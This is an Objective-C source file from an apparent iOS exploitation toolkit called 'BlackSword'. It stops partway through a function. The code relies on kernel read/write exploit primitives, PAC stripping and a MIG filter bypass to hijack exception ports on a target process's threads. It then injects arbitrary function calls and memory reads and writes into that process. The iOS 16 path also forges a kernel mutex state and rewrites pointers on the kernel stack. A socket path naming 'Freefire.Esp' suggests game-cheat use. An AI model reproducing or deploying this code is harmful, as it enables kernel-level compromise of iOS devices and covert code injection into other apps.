//
//  remote_call.m
//  BlackSword
//
//  Created by seo on 3/29/26.
//

#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <pthread.h>
#import <errno.h>
#import <sys/mman.h>
#import <sys/socket.h>
#import <sys/un.h>
#import <unistd.h>
#import <stdint.h>
#import <stdlib.h>
#import <string.h>
#import <mach-o/dyld.h>
#include <sys/sysctl.h>
#include <sys/proc.h>

#import "RemoteCall.h"
#import "../VPhoneDebug.h"
#import "VM.h"
#import "Exception.h"
#import "PAC.h"
#import "Thread.h"
#import "MigFilterBypassThread.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/krw.h"
#import "../kexploit/offsets.h"
#import "../kexploit/kutils.h"
#import "../kexploit/xpaci.h"// xnu-8796 (iOS 16.x) task-side threads queue head offset (KeepSword lara,
// device-proven on 16.x). 17+ uses off_task_threads_next as before.
extern bool gBlackSwordIOSBelow17;

extern bool gIsPACSupported;
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t address, mach_vm_size_t size);

// xnu-10002.81.5/osfmk/kern/exc_guard.h
#define EXC_GUARD_ENCODE_TYPE(code, type) \
    ((code) |= (((uint64_t)(type) & 0x7ull) << 61))
#define EXC_GUARD_ENCODE_FLAVOR(code, flavor) \
    ((code) |= (((uint64_t)(flavor) & 0x1fffffffull) << 32))
#define EXC_GUARD_ENCODE_TARGET(code, target) \
    ((code) |= (((uint64_t)(target) & 0xffffffffull)))


// xnu-10002.81.5/osfmk/mach/arm/_structs.h
#define __DARWIN_ARM_THREAD_STATE64_USER_DIVERSIFIER_MASK 0xff000000
#define __DARWIN_ARM_THREAD_STATE64_FLAGS_IB_SIGNED_LR 0x2
#define __DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_PC 0x4
#define __DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_LR 0x8

// from pe_main.js
#define SHMEM_CACHE_SIZE                256
#define FAKE_PC_TROJAN_CREATOR          0x101
#define FAKE_LR_TROJAN_CREATOR          0x201
#define FAKE_PC_TROJAN                  0x301
#define FAKE_LR_TROJAN                  0x401

// from https://github.com/nickingravallo/Machium/blob/main/Machium/Breakpoint.h
#define BREAKPOINT_ENABLE 481
#define BREAKPOINT_DISABLE 0

uint64_t g_RC_targetProcOverride = 0;
uint64_t g_RC_gadgetPacia = 0;

static pthread_mutex_t g_universal_ipc_mutex;
static pthread_once_t g_universal_ipc_mutex_once = PTHREAD_ONCE_INIT;

static void init_universal_mutex(void)
{
    pthread_mutexattr_t attr;
    pthread_mutexattr_init(&attr);
    pthread_mutexattr_settype(&attr, PTHREAD_MUTEX_RECURSIVE);
    pthread_mutex_init(&g_universal_ipc_mutex, &attr);
    pthread_mutexattr_destroy(&attr);
}

uint64_t do_remote_call_temp_internal(int timeout, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7);
uint64_t do_remote_call_stable_addr_internal(int timeout, uint64_t pcAddr, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7);
bool remote_read_internal(uint64_t src, void *dst, uint64_t size);
bool remote_write_internal(uint64_t dst, const void *src, uint64_t size);
int destroy_remote_call_internal(void);
void abandon_remote_call_internal(void);

static __thread RemoteCallInitFailure g_RC_lastInitFailure = RemoteCallInitFailureNone;
static __thread uint32_t g_RC_lastInitFailurePid = 0;

typedef struct RemoteCallState {
    uint64_t taskAddr;
    bool creatingExtraThread;
    mach_port_t firstExceptionPort;
    mach_port_t secondExceptionPort;
    uint64_t firstExceptionPortAddr;
    uint64_t secondExceptionPortAddr;
    pthread_t dummyThread;
    mach_port_t dummyThreadMach;
    uint64_t dummyThreadAddr;
    uint64_t dummyThreadTro;
    uint64_t selfThreadAddr;
    uint32_t selfThreadCtid;
    arm_thread_state64_internal originalState;
    uint64_t vmMap;
    uint64_t callThreadAddr;
    uint64_t trojanThreadAddr;
    int pid;
    bool success;
    NSMutableArray<NSNumber *> *threadList;
    uint64_t trojanMem;
    struct VMShmem shmemCache[SHMEM_CACHE_SIZE];
    uint64_t shmemUseCounter[SHMEM_CACHE_SIZE];
    uint64_t shmemClock;
    uint64_t shmemEvictions;
    int firstExceptionTimeoutMS;
    int stableExceptionTimeoutFloorMS;
    bool originalThreadOnly;
    bool vphoneBridge;
} RemoteCallState;

static RemoteCallState g_RC_defaultState = { .success = true, .stableExceptionTimeoutFloorMS = 10000 };
static __thread RemoteCallState *g_RC_currentState;

@interface RemoteCallSession ()
- (RemoteCallState *)remoteCallStatePointer;
@end

static RemoteCallState *remote_call_current_state(void)
{
    if (!g_RC_currentState)
        g_RC_currentState = &g_RC_defaultState;
    return g_RC_currentState;
}

static RemoteCallState *remote_call_push_state(RemoteCallState *state)
{
    RemoteCallState *previous = remote_call_current_state();
    g_RC_currentState = state ?: &g_RC_defaultState;
    return previous;
}

static void remote_call_pop_state(RemoteCallState *previous)
{
    g_RC_currentState = previous ?: &g_RC_defaultState;
}

#define g_RC_taskAddr              (remote_call_current_state()->taskAddr)
#define g_RC_creatingExtraThread   (remote_call_current_state()->creatingExtraThread)
#define g_RC_firstExceptionPort    (remote_call_current_state()->firstExceptionPort)
#define g_RC_secondExceptionPort   (remote_call_current_state()->secondExceptionPort)
#define g_RC_firstExceptionPortAddr  (remote_call_current_state()->firstExceptionPortAddr)
#define g_RC_secondExceptionPortAddr (remote_call_current_state()->secondExceptionPortAddr)
#define g_RC_dummyThread           (remote_call_current_state()->dummyThread)
#define g_RC_dummyThreadMach       (remote_call_current_state()->dummyThreadMach)
#define g_RC_dummyThreadAddr       (remote_call_current_state()->dummyThreadAddr)
#define g_RC_dummyThreadTro        (remote_call_current_state()->dummyThreadTro)
#define g_RC_selfThreadAddr        (remote_call_current_state()->selfThreadAddr)
#define g_RC_selfThreadCtid        (remote_call_current_state()->selfThreadCtid)
#define g_RC_originalState         (remote_call_current_state()->originalState)
#define g_RC_vmMap                 (remote_call_current_state()->vmMap)
#define g_RC_callThreadAddr        (remote_call_current_state()->callThreadAddr)
#define g_RC_trojanThreadAddr      (remote_call_current_state()->trojanThreadAddr)
#define g_RC_pid                   (remote_call_current_state()->pid)
#define g_RC_success               (remote_call_current_state()->success)
#define g_RC_threadList            (remote_call_current_state()->threadList)
#define g_RC_trojanMem             (remote_call_current_state()->trojanMem)
#define g_RC_shmemCache            (remote_call_current_state()->shmemCache)
#define g_RC_shmemUseCounter       (remote_call_current_state()->shmemUseCounter)
#define g_RC_shmemClock            (remote_call_current_state()->shmemClock)
#define g_RC_shmemEvictions        (remote_call_current_state()->shmemEvictions)
#define g_RC_firstExceptionTimeoutMS (remote_call_current_state()->firstExceptionTimeoutMS)
#define g_RC_stableExceptionTimeoutFloorMS (remote_call_current_state()->stableExceptionTimeoutFloorMS)
#define g_RC_originalThreadOnly      (remote_call_current_state()->originalThreadOnly)
#define g_RC_vphoneBridge            (remote_call_current_state()->vphoneBridge)

static void remote_call_note_init_failure(RemoteCallInitFailure failure, uint32_t pid)
{
    g_RC_lastInitFailure = failure;
    g_RC_lastInitFailurePid = pid;
}

RemoteCallInitFailure remote_call_last_init_failure(void)
{
    return g_RC_lastInitFailure;
}

uint32_t remote_call_last_init_failure_pid(void)
{
    return g_RC_lastInitFailurePid;
}

const char *remote_call_init_failure_description(RemoteCallInitFailure failure)
{
    switch (failure) {
        case RemoteCallInitFailureNone: return "none";
        case RemoteCallInitFailureKRWUnavailable: return "KRW unavailable";
        case RemoteCallInitFailureProcessMissing: return "process not found";
        case RemoteCallInitFailureInvalidTask: return "invalid task";
        case RemoteCallInitFailureExceptionPort: return "exception port setup failed";
        case RemoteCallInitFailureTaskGuard: return "task EXC_GUARD setup failed";
        case RemoteCallInitFailureLocalThread: return "local bootstrap thread setup failed";
        case RemoteCallInitFailureNoTargetThreads: return "no injectable target threads";
        case RemoteCallInitFailureFirstExceptionTimeout: return "target did not deliver bootstrap exception";
        case RemoteCallInitFailureOther: return "other RemoteCall init failure";
    }
    return "unknown RemoteCall init failure";
}

static bool remote_call_verbose_logging(void)
{
    const char *env = getenv("RC_VERBOSE");
    return env && env[0] && strcmp(env, "0") != 0;
}

#define RC_DEBUG(...) do { if (remote_call_verbose_logging()) printf(__VA_ARGS__); } while (0)

static bool remote_call_should_log_result(const char *name, bool stable)
{
    if (remote_call_verbose_logging())
        return true;

    if (!name)
        return true;

    static const char *quietSymbols[] = {
        "malloc",
        "free",
        "objc_msgSend",
        "objc_msgSendSuper",
        "objc_msgSendSuper2",
        "sel_registerName",
        "sel_getUid",
        "objc_getClass",
        "objc_lookUpClass",
        "objc_allocateClassPair",
        "object_getClass",
        "object_getClassName",
        "class_getName",
        "class_getSuperclass",
        "class_getInstanceMethod",
        "class_getClassMethod",
        "class_getInstanceVariable",
        "class_getInstanceSize",
        "class_respondsToSelector",
        "method_getTypeEncoding",
        "method_getName",
        "method_getImplementation",
        "ivar_getOffset",
        "ivar_getName",
        "ivar_getTypeEncoding",
        "strdup",
        "strcmp",
        "strlen",
        "memcpy",
        "memcmp",
        "CFStringCreateWithCString",
        "CFStringCreateWithCStringNoCopy",
        "CFStringGetCStringPtr",
        "CFStringGetLength",
        "CFNumberGetValue",
        "CFRelease",
        "CFRetain",
        "dlopen",
        "dlsym",
        "dladdr",
        "IOServiceMatching",
        "IOServiceGetMatchingService",
        "IORegistryEntryCreateCFProperty",
        "IOObjectRelease",
        "memset",
        "getpid",
        "pthread_create_suspended_np",
        "pthread_mach_thread_np",
        "thread_resume",
        "mmap",
        "sandbox_extension_issue_file",
        "sandbox_extension_issue_file_to_process",
        "sandbox_extension_consume",
    };

    for (size_t i = 0; i < sizeof(quietSymbols) / sizeof(quietSymbols[0]); i++) {
        if (strcmp(name, quietSymbols[i]) == 0)
            return false;
    }

    // Log-once symbols: emit the first invocation so it's visible in the log,
    // then go silent so per-window / per-iteration loops don't flood. CAS
    // means concurrent first-callers never both win.
    static struct { const char *name; volatile int logged; } logOnceTable[] = {
        { "objc_setAssociatedObject", 0 },
        { "objc_getAssociatedObject", 0 },
    };
    for (size_t i = 0; i < sizeof(logOnceTable) / sizeof(logOnceTable[0]); i++) {
        if (strcmp(name, logOnceTable[i].name) == 0) {
            return __sync_bool_compare_and_swap(&logOnceTable[i].logged, 0, 1);
        }
    }

    if (!stable)
        return true;

    return true;
}

#define CY_VPHONE_BRIDGE_MAGIC 0x43595342u
#define CY_VPHONE_BRIDGE_SOCK "/private/var/mobile/Library/Caches/Ds.Freefire.Esp.vphone-springboard.sock"

typedef struct __attribute__((packed)) {
    uint32_t magic;
    uint32_t op;
    uint64_t addr;
    uint64_t size;
    uint64_t args[8];
    char name[128];
} CYVPhoneBridgeRequest;

typedef struct __attribute__((packed)) {
    uint32_t magic;
    uint32_t status;
    uint64_t result;
    uint64_t extra;
} CYVPhoneBridgeResponse;

static bool rc_read_full_fd(int fd, void *buf, size_t len)
{
    uint8_t *p = (uint8_t *)buf;
    while (len > 0) {
        ssize_t n = read(fd, p, len);
        if (n == 0) return false;
        if (n < 0) {
            if (errno == EINTR) continue;
            return false;
        }
        p += (size_t)n;
        len -= (size_t)n;
    }
    return true;
}

static bool rc_write_full_fd(int fd, const void *buf, size_t len)
{
    const uint8_t *p = (const uint8_t *)buf;
    while (len > 0) {
        ssize_t n = write(fd, p, len);
        if (n < 0) {
            if (errno == EINTR) continue;
            return false;
        }
        if (n == 0) return false;
        p += (size_t)n;
        len -= (size_t)n;
    }
    return true;
}

static int rc_vphone_bridge_connect(void)
{
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) return -1;

    struct sockaddr_un sun;
    memset(&sun, 0, sizeof(sun));
    sun.sun_family = AF_UNIX;
    strlcpy(sun.sun_path, CY_VPHONE_BRIDGE_SOCK, sizeof(sun.sun_path));
    if (connect(fd, (struct sockaddr *)&sun, sizeof(sun)) != 0) {
        close(fd);
        return -1;
    }
    return fd;
}

static bool rc_vphone_bridge_request(CYVPhoneBridgeRequest *req,
                                     CYVPhoneBridgeResponse *resp,
                                     const void *writeData,
                                     void *readData)
{
    if (!req || !resp) return false;
    req->magic = CY_VPHONE_BRIDGE_MAGIC;

    int fd = rc_vphone_bridge_connect();
    if (fd < 0) {
        printf("[VPHONE-BRIDGE] connect failed errno=%d\n", errno);
        return false;
    }

    bool ok = rc_write_full_fd(fd, req, sizeof(*req));
    if (ok && writeData && req->op == 5 && req->size)
        ok = rc_write_full_fd(fd, writeData, (size_t)req->size);
    if (ok)
        ok = rc_read_full_fd(fd, resp, sizeof(*resp));
    if (ok && resp->magic != CY_VPHONE_BRIDGE_MAGIC)
        ok = false;
    if (ok && readData && req->op == 4 && resp->status == 0 && resp->extra)
        ok = rc_read_full_fd(fd, readData, (size_t)resp->extra);

    close(fd);
    return ok;
}

static bool rc_vphone_bridge_ping(void)
{
    CYVPhoneBridgeRequest req = { .op = 1 };
    CYVPhoneBridgeResponse resp = {0};
    return rc_vphone_bridge_request(&req, &resp, NULL, NULL) &&
           resp.status == 0 && resp.result == 1;
}

static uint64_t rc_vphone_bridge_call(uint32_t op, uint64_t pcAddr, const char *name,
                                      uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
                                      uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    CYVPhoneBridgeRequest req = {0};
    CYVPhoneBridgeResponse resp = {0};
    req.op = op;
    req.addr = pcAddr;
    req.args[0] = x0; req.args[1] = x1; req.args[2] = x2; req.args[3] = x3;
    req.args[4] = x4; req.args[5] = x5; req.args[6] = x6; req.args[7] = x7;
    if (name && name[0])
        strlcpy(req.name, name, sizeof(req.name));

    if (!rc_vphone_bridge_request(&req, &resp, NULL, NULL) || resp.status != 0) {
        printf("[VPHONE-BRIDGE] call failed op=%u name=%s addr=%#llx status=%u\n",
               op, name ?: "(null)", pcAddr, resp.status);
        g_RC_success = false;
        return 0;
    }
    return resp.result;
}

static bool rc_vphone_bridge_unsafe_addr_call_name(const char *name)
{
    if (!name || !name[0]) return false;

    static const char *blocked[] = {
        "IOServiceMatching",
        "IOServiceGetMatchingService",
        "IORegistryEntryCreateCFProperty",
        "IOObjectRelease",
        "SBWorkspaceKillApplication",
    };
    for (size_t i = 0; i < sizeof(blocked) / sizeof(blocked[0]); i++) {
        if (strcmp(name, blocked[i]) == 0) return true;
    }
    return false;
}

static bool rc_vphone_bridge_read(uint64_t src, void *dst, uint64_t size)
{
    if (!dst || size == 0) return true;
    if (size > 0x100000) return false;
    CYVPhoneBridgeRequest req = { .op = 4, .addr = src, .size = size };
    CYVPhoneBridgeResponse resp = {0};
    bool ok = rc_vphone_bridge_request(&req, &resp, NULL, dst) &&
              resp.status == 0 && resp.extra == size;
    if (!ok) g_RC_success = false;
    return ok;
}

static bool rc_vphone_bridge_write(uint64_t dst, const void *src, uint64_t size)
{
    if (!src || size == 0) return true;
    if (size > 0x100000) return false;
    CYVPhoneBridgeRequest req = { .op = 5, .addr = dst, .size = size };
    CYVPhoneBridgeResponse resp = {0};
    bool ok = rc_vphone_bridge_request(&req, &resp, src, NULL) &&
              resp.status == 0;
    if (!ok) g_RC_success = false;
    return ok;
}

static void release_shmem_slot(int i)
{
    if (i < 0 || i >= SHMEM_CACHE_SIZE) return;
    uint64_t mappingAddress = g_RC_shmemCache[i].mappingAddress
        ? g_RC_shmemCache[i].mappingAddress : g_RC_shmemCache[i].localAddress;
    uint64_t mappingSize = g_RC_shmemCache[i].mappingSize
        ? g_RC_shmemCache[i].mappingSize : PAGE_SIZE;
    if (mappingAddress) {
        mach_vm_deallocate(mach_task_self_,
                           (mach_vm_address_t)mappingAddress,
                           (mach_vm_size_t)mappingSize);
    }
    if (g_RC_shmemCache[i].port) {
        mach_port_deallocate(mach_task_self_, (mach_port_name_t)g_RC_shmemCache[i].port);
    }
    memset(&g_RC_shmemCache[i], 0, sizeof(g_RC_shmemCache[i]));
    g_RC_shmemUseCounter[i] = 0;
}

static void clear_remote_shmem_cache(void)
{
    for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
        if (g_RC_shmemCache[i].used) release_shmem_slot(i);
    }
    g_RC_shmemClock = 0;
    g_RC_shmemEvictions = 0;
}

static uint32_t reap_dead_port_names(const char *reason)
{
    mach_port_name_array_t names = NULL;
    mach_port_type_array_t types = NULL;
    mach_msg_type_number_t namesCount = 0;
    mach_msg_type_number_t typesCount = 0;
    kern_return_t kr = mach_port_names(mach_task_self_, &names, &namesCount, &types, &typesCount);
    if (kr != KERN_SUCCESS) return 0;

    mach_msg_type_number_t limit = namesCount < typesCount ? namesCount : typesCount;
    uint32_t dead = 0;
    for (mach_msg_type_number_t i = 0; i < limit; i++) {
        if ((types[i] & MACH_PORT_TYPE_DEAD_NAME) == 0) continue;
        if (mach_port_deallocate(mach_task_self_, names[i]) == KERN_SUCCESS) {
            dead++;
        }
    }

    if (dead && remote_call_verbose_logging()) {
        static volatile uint64_t reapTotal = 0;
        static volatile uint64_t reapEvents = 0;
        uint64_t total = __sync_add_and_fetch(&reapTotal, dead);
        uint64_t events = __sync_add_and_fetch(&reapEvents, 1);
        printf("[RemoteCall] reaped %u ports current=%u cumulative=%llu events=%llu\n",
               dead, namesCount, (unsigned long long)total, (unsigned long long)events);
    }

    if (names) {
        vm_deallocate(mach_task_self_,
                      (vm_address_t)names,
                      (vm_size_t)namesCount * sizeof(mach_port_name_t));
    }
    if (types) {
        vm_deallocate(mach_task_self_,
                      (vm_address_t)types,
                      (vm_size_t)typesCount * sizeof(mach_port_type_t));
    }
    return dead;
}

static void reap_dead_port_names_if_needed(const char *reason)
{
    static volatile uint32_t signCount = 0;
    uint32_t count = __sync_add_and_fetch(&signCount, 1);
    if ((count & 0x3f) != 0) return;
    (void)reap_dead_port_names(reason);
}

// ------------------------------------------------------------------
// iOS 16 exception-port install (KeepSword lara setExceptionPortOnThreadIOS16,
// device-proven on iPhone 12 / 16.6). Ported fix15.
//
// Mechanism: a suspended helper pthread whose entry point is
// thread_set_exception_ports(dummyMach, ...). Before resume, the dummy
// thread's mutex word is forced to the interlock-only state, so when the
// helper runs and the kernel tries to lock the dummy thread's mutex inside
// thread_set_exception_ports, the helper blocks IN KERNEL with its stack
// holding a reference to the dummy thread's TRO. We then rewrite every
// dummy-TRO reference on the helper's kernel stack (plus the saved x27) to
// the TARGET thread's TRO — so when the mutex releases, the exception actions
// land on the target thread instead of the dummy.
//
// arm64e note: TRO references on the kernel stack are PAC-signed, so all
// matching is done through __xpaci comparison, never raw memmem.
// ------------------------------------------------------------------
#define RC16_OFF_THREAD_RO_EXC_ACTIONS   0x58
#define RC16_KERNEL_SAVED_X27            0x40
#define RC16_EXC_GUARD_INDEX             12
#define RC16_EXCEPTION_ACTION_SIZE       0x20
#define RC16_EXCEPTION_ACTION_PORT       0x0
#define RC16_EXCEPTION_ACTION_FLAVOR     0x8
#define RC16_EXCEPTION_ACTION_BEHAVIOR   0xc
#define RC16_LCK_MTX_INTERLOCK_ONLY      0x10000000
#define RC16_ZONE_WRITE_LEN              0x20

static struct {
    uint64_t threadRo;
    uint64_t actions;
} g_rc16_exception_actions_restore[8];
static int g_rc16_exception_actions_restore_count = 0;
static bool g_rc16_shared_transplant_applied = false;

// fix17: on iOS 16.6 the kernel PAC-signs ipc_port pointers stored in
// exception actions (upper bits [63:38]); xpaci only strips bits [63:56] and
// cannot reconcile that with the raw port pointer. lara's nativestrip —
// compare the low 39 VA bits — is the device-proven comparator.
static bool rc16_ptr_matches(uint64_t lhs, uint64_t rhs) {
    if (lhs == rhs) return true;
    if (!lhs || !rhs) return false;
    return (lhs & 0x7FFFFFFFFFULL) == (rhs & 0x7FFFFFFFFFULL);
}

static bool rc16_find_ptr_match(const void *buffer, size_t size, uint64_t needle,
                                size_t *offsetOut, uint64_t *valueOut) {
    const uint8_t *bytes = (const uint8_t *)buffer;
    for (size_t off = 0; off + sizeof(uint64_t) <= size; off += sizeof(uint64_t)) {
        uint64_t value = 0;
        memcpy(&value, bytes + off, sizeof(value));
        if (rc16_ptr_matches(value, needle)) {
            if (offsetOut) *offsetOut = off;
            if (valueOut) *valueOut = value;
            return true;
        }
    }
    return false;
}

static int rc16_replace_ptr_matches(uint64_t base, size_t size,
                                    uint64_t needle, uint64_t replacement) {
    uint8_t *buffer = malloc(size);
    if (!buffer) return 0;
    memset(buffer, 0, size);
    kreadbuf(base, buffer, size);

    int count = 0;
    for (size_t off = 0; off + sizeof(uint64_t) <= size; off += sizeof(uint64_t)) {
        uint64_t value = 0;
        memcpy(&value, buffer + off, sizeof(value));
        if (!rc16_ptr_matches(value, needle)) continue;
        kwrite64(base + off, replacement);
        if (rc16_ptr_matches(kread64(base + off), replacement)) count++;
    }
    free(buffer);
    return count;
}

static bool rc16_write64_in_zone_block(uint64_t addr, uint64_t value) {
    uint64_t base = addr & ~((uint64_t)RC16_ZONE_WRITE_LEN - 1);
    uint8_t block[RC16_ZONE_WRITE_LEN] = {0};
    kreadbuf(base, block, sizeof(block));
    size_t off = (size_t)(addr - base);
    if (off + sizeof(value) > sizeof(block)) return false;
    memcpy(block + off, &value, sizeof(value));
    kwrite_zone_element(base, block, sizeof(block));
    return kread64(addr) == value;
}

static void rc16_remember_exception_actions(uint64_t threadRo, uint64_t actions) {
    if (!threadRo) return;
    for (int i = 0; i < g_rc16_exception_actions_restore_count; i++) {
        if (g_rc16_exception_actions_restore[i].threadRo == threadRo) return;
    }
    if (g_rc16_exception_actions_restore_count >= (int)(sizeof(g_rc16_exception_actions_restore) / sizeof(g_rc16_exception_actions_restore[0])))
        return;
    g_rc16_exception_actions_restore[g_rc16_exception_actions_restore_count].threadRo = threadRo;
    g_rc16_exception_actions_restore[g_rc16_exception_actions_restore_count].actions = actions;
    g_rc16_exception_actions_restore_count++;
}

void rc16_restore_exception_actions(void) {
    for (int i = 0; i < g_rc16_exception_actions_restore_count; i++) {
        uint64_t tro = g_rc16_exception_actions_restore[i].threadRo;
        uint64_t actions = g_rc16_exception_actions_restore[i].actions;
        rc16_write64_in_zone_block(tro + RC16_OFF_THREAD_RO_EXC_ACTIONS, actions);
        printf("[rc16] restore exc-actions tro=%#llx actions=%#llx\n", tro, actions);
    }
    g_rc16_exception_actions_restore_count = 0;
}

static bool rc16_verify_exception_actions(uint64_t thread, mach_port_t exceptionPort, const char *stage) {
    uint64_t tro = thread_get_t_tro(thread);
    uint64_t actions = tro ? kread64(tro + RC16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
    uint64_t guardAction = actions + (RC16_EXC_GUARD_INDEX * RC16_EXCEPTION_ACTION_SIZE);
    // fix17: plain mach_port_allocate'd exception ports have ip_kobject == 0,
    // so the kobject lookup always returned 0 and the verify NEVER passed —
    // even when the swapped thread_set_exception_ports had installed a fresh,
    // correctly-populated actions array (behavior/flavor already matched).
    // The correct expected value is the port's ipc_port pointer (lara's
    // rc_task_get_ipc_port_object). Secondary reference: the dummy thread's
    // EXC_GUARD slot, populated by the userspace shared-actions call.
    uint64_t expectedPort = task_get_ipc_port_object(task_self(), exceptionPort);
    uint64_t port = actions ? kread64(guardAction + RC16_EXCEPTION_ACTION_PORT) : 0;
    uint32_t behavior = actions ? kread32(guardAction + RC16_EXCEPTION_ACTION_BEHAVIOR) : 0;
    uint32_t flavor = actions ? kread32(guardAction + RC16_EXCEPTION_ACTION_FLAVOR) : 0;
    uint64_t dummyPortSlot = 0;
    if (g_RC_dummyThreadTro && is_kaddr_valid(g_RC_dummyThreadTro)) {
        dummyPortSlot = kread64(g_RC_dummyThreadTro + RC16_OFF_THREAD_RO_EXC_ACTIONS +
                                (RC16_EXC_GUARD_INDEX * RC16_EXCEPTION_ACTION_SIZE) +
                                RC16_EXCEPTION_ACTION_PORT);
    }
    bool portOk = rc16_ptr_matches(port, expectedPort) ||
                  (dummyPortSlot && rc16_ptr_matches(port, dummyPortSlot));
    bool ok = actions && portOk &&
              behavior == (EXCEPTION_STATE | MACH_EXCEPTION_CODES) &&
              flavor == ARM_THREAD_STATE64;
    printf("[rc16] verify exc-actions %s: thread=%#llx tro=%#llx actions=%#llx port=%#llx expected=%#llx dummy=%#llx behavior=%#x flavor=%#x ok=%d\n",
           stage, thread, tro, actions, port, expectedPort, dummyPortSlot, behavior, flavor, ok);
    return ok;
}

static bool rc16_install_shared_dummy_exception_actions(uint64_t thread, mach_port_t exceptionPort,
                                                        mach_port_t dummyThreadMach, uint64_t dummyTro,
                                                        uint32_t exceptionMask) {
    kern_return_t kr = thread_set_exception_ports(dummyThreadMach, exceptionMask, exceptionPort,
                                                  EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                                  ARM_THREAD_STATE64);
    uint64_t targetTro = thread_get_t_tro(thread);
    uint64_t targetOldActions = targetTro ? kread64(targetTro + RC16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
    uint64_t dummyActions = dummyTro ? kread64(dummyTro + RC16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
    printf("[rc16] shared-actions fallback: kr=%#x thread=%#llx target_tro=%#llx dummy_tro=%#llx dummy_actions=%#llx\n",
           kr, thread, targetTro, dummyTro, dummyActions);
    if (!targetTro || !is_kaddr_valid(targetTro)) return false;
    if (!dummyActions || !is_kaddr_valid(dummyActions)) return false;

    rc16_remember_exception_actions(targetTro, targetOldActions);
    uint64_t writeAddr = targetTro + RC16_OFF_THREAD_RO_EXC_ACTIONS;
    bool wrote = rc16_write64_in_zone_block(writeAddr, dummyActions);
    bool applied = wrote && rc16_ptr_matches(kread64(writeAddr), dummyActions);
    // fix17: while the transplant is live the target's exc_actions pointer
    // aliases the dummy's array — clearing the dummy's exception ports would
    // zero the target's EXC_GUARD slot and turn the next inject into an
    // unhandled-exception crash. Teardown must skip the clear in this case.
    g_rc16_shared_transplant_applied = applied;
    return applied;
}

bool set_exception_port_on_thread_ios16(mach_port_t exceptionPort, uint64_t currThread, bool useMigFilterBypass) {
    bool success = false;
    g_rc16_shared_transplant_applied = false;

    void *thread_set_exception_ports_addr = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    void *pthread_exit_addr = dlsym(RTLD_DEFAULT, "pthread_exit");
    if (!thread_set_exception_ports_addr || !pthread_exit_addr) return false;
    if (!g_RC_dummyThreadMach || !is_kaddr_valid(g_RC_dummyThreadAddr) ||
        !is_kaddr_valid(g_RC_dummyThreadTro) || !is_kaddr_valid(currThread)) {
        printf("[rc16] prerequisites missing dummy mach=%#x addr=%#llx tro=%#llx target=%#llx\n",
               g_RC_dummyThreadMach, g_RC_dummyThreadAddr, g_RC_dummyThreadTro, currThread);
        return false;
    }

    pthread_t pthread = NULL;
    int pthreadErr = pthread_create_suspended_np(&pthread, NULL,
        (void *(*)(void *))thread_set_exception_ports_addr, NULL);
    if (pthreadErr != 0 || !pthread) return false;

    mach_port_t machThread = pthread_mach_thread_np(pthread);
    if (machThread == MACH_PORT_NULL) {
        pthread_cancel(pthread);
        return false;
    }
    uint64_t machThreadAddr = task_get_ipc_port_kobject(task_self(), machThread);
    if (!machThreadAddr || !is_kaddr_valid(machThreadAddr)) {
        pthread_cancel(pthread);
        return false;
    }

    if (useMigFilterBypass)
        mig_bypass_monitor_threads(g_RC_selfThreadAddr, machThreadAddr);

    arm_thread_state64_internal state;
    memset(&state, 0, sizeof(state));
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(machThread, ARM_THREAD_STATE64, (thread_state_t)&state, &count);
    if (kr != KERN_SUCCESS) {
        pthread_cancel(pthread);
        return false;
    }

    arm_thread_state64_set_pc_fptr(state, thread_set_exception_ports_addr);
    arm_thread_state64_set_lr_fptr(state, pthread_exit_addr);

    uint64_t exceptionMask = EXC_MASK_GUARD |
                             EXC_MASK_BAD_ACCESS |
                             EXC_MASK_BAD_INSTRUCTION |
                             EXC_MASK_BREAKPOINT |
                             EXC_MASK_ARITHMETIC;

    state.__x[0] = g_RC_dummyThreadMach;
    state.__x[1] = exceptionMask;
    state.__x[2] = exceptionPort;
    state.__x[3] = EXCEPTION_STATE | MACH_EXCEPTION_CODES;
    state.__x[4] = ARM_THREAD_STATE64;

    if (useMigFilterBypass) usleep(100000);

    if (!thread_set_state_wrapper(machThread, machThreadAddr, &state)) {
        pthread_cancel(pthread);
        return false;
    }
    if (useMigFilterBypass) usleep(100000);

    // Force the dummy thread's mutex into interlock-only state so the helper
    // blocks inside thread_set_exception_ports and keeps a live kernel stack.
    uint32_t dummyOriginalMutex = kread32(g_RC_dummyThreadAddr + off_thread_mutex_lck_mtx_data);
    kwrite32(g_RC_dummyThreadAddr + off_thread_mutex_lck_mtx_data, RC16_LCK_MTX_INTERLOCK_ONLY);
    printf("[rc16] helper staged target=%#llx dummy mutex fake=%#x original=%#x\n",
           currThread, kread32(g_RC_dummyThreadAddr + off_thread_mutex_lck_mtx_data), dummyOriginalMutex);

    if (!thread_resume_wrapper(machThread)) {
        kwrite32(g_RC_dummyThreadAddr + off_thread_mutex_lck_mtx_data, dummyOriginalMutex);
        pthread_cancel(pthread);
        return false;
    }

    uint64_t targetTro = thread_get_t_tro(currThread);
    uint64_t targetActionsBefore = targetTro ? kread64(targetTro + RC16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
    if (targetTro) rc16_remember_exception_actions(targetTro, targetActionsBefore);

    for (int i = 0; i < 10; i++) {
        usleep(200000);

        uint64_t kstack = thread_get_kstackptr(machThreadAddr);
        if (!kstack) {
            printf("[rc16] iter %d kstack=0 retry\n", i);
            continue;
        }

        uint64_t kernelSP = kread64(kstack + off_arm_kernel_saved_state_sp);
